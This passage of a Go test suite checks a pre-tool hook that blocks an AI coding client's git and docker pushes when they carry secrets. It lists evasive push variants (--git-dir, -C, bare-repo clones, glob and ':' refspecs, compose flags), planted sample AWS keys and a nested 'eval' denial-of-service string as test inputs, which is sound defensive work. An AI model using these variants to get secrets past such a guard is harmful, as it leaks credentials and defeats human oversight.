		_ = os.WriteFile(filepath.Join(relSecret, "s.txt"), []byte("AKIA"+"IOSFODNN7EXAMPLE\n"), 0644)
		runGit(relSecret, "add", "s.txt")
		runGit(relSecret, "commit", "-m", "secret")
		evParent := &DefaultEvaluator{WorktreeRoot: parentDir}
		for _, cmd := range []string{
			"git --git-dir=sub/secret/.git push origin main",
			"git -C sub/secret --git-dir=.git push origin main",
			"git -C sub/secret --work-tree=/tmp push origin main",
		} {
			decRelGD, err := evParent.Evaluate(context.Background(), &NormalizedHookInput{
				Client:  ClientClaude,
				Event:   EventPreTool,
				Command: cmd,
				CWD:     parentDir,
			})
			if err != nil || decRelGD.Allow || decRelGD.Code != "FABRIAL_PUSH_GATE_SECRET_DETECTED" {
				t.Fatalf("expected %q to block secret, dec=%+v err=%v", cmd, decRelGD, err)
			}
		}

		// 8b2. Bare git repository push (`git clone --bare` + `git -C <bare.git> push`) MUST block secret!
		bareRepo := filepath.Join(t.TempDir(), "b.git")
		runGit(relSecret, "clone", "--bare", ".", bareRepo)
		decBare, err := evParent.Evaluate(context.Background(), &NormalizedHookInput{
			Client:  ClientClaude,
			Event:   EventPreTool,
			Command: "git -C " + filepath.ToSlash(bareRepo) + " push origin main",
			CWD:     parentDir,
		})
		if err != nil || decBare.Allow || decBare.Code != "FABRIAL_PUSH_GATE_SECRET_DETECTED" {
			t.Fatalf("expected bare repo git -C <bare.git> push to block secret, dec=%+v err=%v", decBare, err)
		}

		// 8c. Multi-ref starvation check: 22 newer commits on main MUST NOT starve older leak branch!
		for i := 0; i < 22; i++ {
			_ = os.WriteFile(filepath.Join(secretRepo, "a.txt"), []byte(fmt.Sprintf("ok-%d\n", i)), 0644)
			runGit(secretRepo, "add", "a.txt")
			runGit(secretRepo, "commit", "-m", fmt.Sprintf("clean-%d", i))
		}
		evSec := &DefaultEvaluator{WorktreeRoot: secretRepo}
		decStarve, err := evSec.Evaluate(context.Background(), &NormalizedHookInput{
			Client:  ClientClaude,
			Event:   EventPreTool,
			Command: "git push origin main leak",
			CWD:     secretRepo,
		})
		if err != nil || decStarve.Allow || decStarve.Code != "FABRIAL_PUSH_GATE_SECRET_DETECTED" {
			t.Fatalf("expected multi-ref push `main leak` to scan leak without starvation, dec=%+v err=%v", decStarve, err)
		}

		// 8d. Glob refspec & bare matching refspec (`:` / `+:`) block leak branch!
		for _, cmd := range []string{
			"git push origin 'refs/heads/*'",
			"git push origin :",
			"git push origin +:",
		} {
			decGlob, err := evSec.Evaluate(context.Background(), &NormalizedHookInput{
				Client:  ClientClaude,
				Event:   EventPreTool,
				Command: cmd,
				CWD:     secretRepo,
			})
			if err != nil || decGlob.Allow || decGlob.Code != "FABRIAL_PUSH_GATE_SECRET_DETECTED" {
				t.Fatalf("expected %q to block leak branch, dec=%+v err=%v", cmd, decGlob, err)
			}
		}
	}

	// 9. docker compose with global value flags (-p, --env-file, --profile) AND service-name fallback to baseDir!
	for _, args := range [][]string{
		{"docker", "compose", "-p", "prod", "push"},
		{"docker", "compose", "--env-file", ".env.prod", "build", "--push"},
		{"docker", "compose", "--profile", "ci", "--progress", "plain", "push"},
	} {
		if pc, ok := ParsePushCommand(args); !ok || pc.Kind != PushKindBuildxPush {
			t.Fatalf("expected %v to match PushKindBuildxPush, got ok=%v pc=%+v", args, ok, pc)
		}
	}
	composeDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(composeDir, "Dockerfile"), []byte("FROM alpine\nENV AWS_SECRET_ACCESS_KEY=supersecretvalue123\n"), 0644); err != nil {
		t.Fatal(err)
	}
	evCompose := &DefaultEvaluator{WorktreeRoot: composeDir}
	decCompose, err := evCompose.Evaluate(context.Background(), &NormalizedHookInput{
		Client:  ClientClaude,
		Event:   EventPreTool,
		Command: "docker compose build --push web",
		CWD:     composeDir,
	})
	if err != nil || decCompose.Allow || decCompose.Code != "FABRIAL_PUSH_GATE_DOCKERFILE_SECRET" {
		t.Fatalf("expected docker compose build --push web to fall back to baseDir Dockerfile and block, dec=%+v err=%v", decCompose, err)
	}

	// 10. Exponential `eval`×16 + 500 tokens DoS bomb MUST finish in <500ms without OOM!
	evalBomb := "git push origin main; " + strings.Repeat("eval ", 16) + strings.Repeat("a ", 500)
	start := time.Now()
	_, err = ev.Evaluate(context.Background(), &NormalizedHookInput{
		Client:  ClientClaude,
		Event:   EventPreTool,
		Command: evalBomb,
		CWD:     ctxDir,
	})
	if err != nil {
		t.Fatalf("eval bomb returned unexpected error: %v", err)
	}
	if elapsed := time.Since(start); elapsed > 500*time.Millisecond {
		t.Fatalf("eval bomb exceeded latency budget: %s", elapsed)
	}
}
